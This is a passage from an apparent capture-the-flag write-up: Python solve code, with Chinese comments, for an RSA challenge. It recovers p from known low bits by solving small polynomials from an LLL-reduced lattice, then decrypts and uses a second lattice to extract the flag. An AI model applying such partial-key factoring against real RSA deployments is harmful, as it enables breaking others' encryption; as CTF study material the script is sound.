            # P(x) = row[0] + (row[1]//X)*x + (row[2]//X^2)*x^2

            c0 = row[0]
            c1 = row[1] // X
            c2 = row[2] // (X*X)

            # 我们在寻找整数根 x。
            # 如果 c2 == 0, 则是线性方程: x = -c0/c1
            if c2 == 0 and c1 != 0:
                if c0 % c1 == 0:
                    x_cand = -c0 // c1
                    p_cand = x_cand * (2**777) + p_low
                    if p_cand > 1 and n_val % p_cand == 0:
                        p = int(p_cand)
                        q = n_val // p
                        print(f"    [+] Found p = {p}")
                        break

            # 如果 c2 != 0, 解二次方程: c2*x^2 + c1*x + c0 = 0
            elif c2 != 0:
                delta = c1*c1 - 4*c2*c0
                if delta >= 0:
                    sq = math.isqrt(delta)
                    if sq * sq == delta:
                        # roots = (-c1 +/- sq) / 2c2
                        for s in [1, -1]:
                            num = -c1 + s*sq
                            den = 2*c2
                            if den != 0 and num % den == 0:
                                x_cand = num // den
                                p_cand = x_cand * (2**777) + p_low
                                if p_cand > 1 and n_val % p_cand == 0:
                                    p = int(p_cand)
                                    q = n_val // p
                                    print(f"    [+] Found p = {p}")
                                    break
            if p: break
        if p: break

    if not p:
        print("[-] Step 3 Failed.")
        return

    # --- Step 4 ---
    phi = (p - 1) * (q - 1)
    d = inverse(e, phi)
    m_val = pow(c_val, d, n_val)
    print(f"    [+] m recovered")

    # --- Step 5: Flag Lattice (Scaled) ---
    print("[*] Step 5: Flag Lattice (Scaled)")

    # Scale last column by S to balance the lattice
    # f0 ~ 2^256, diff ~ 2^99.
    # We want f0 approx S * diff. => S approx 2^157.
    S = 2**160

    M_flag = [
        [1, 0, x_sol * S],
        [0, 1, y_sol * S],
        [0, 0, m_val * S]
    ]

    reduced = lll_reduction_integer(M_flag)

    for row in reduced:
        for sign in [1, -1]:
            try:
                # row[0], row[1] correspond to f0, f1
                part1 = long_to_bytes(abs(row[0]))
                part2 = long_to_bytes(abs(row[1]))

                cands = [part1 + part2, part2 + part1]
                for c in cands:
                    if b'flag{' in c or b'}' in c:
                        print("\n[SUCCESS] Flag: " + c.decode(errors='ignore'))
                        return
            except: pass

    print("[-] Flag auto-check failed.")

if __name__ == "__main__":
    main()
```

![image-20251213133621055](./images/15.webp)
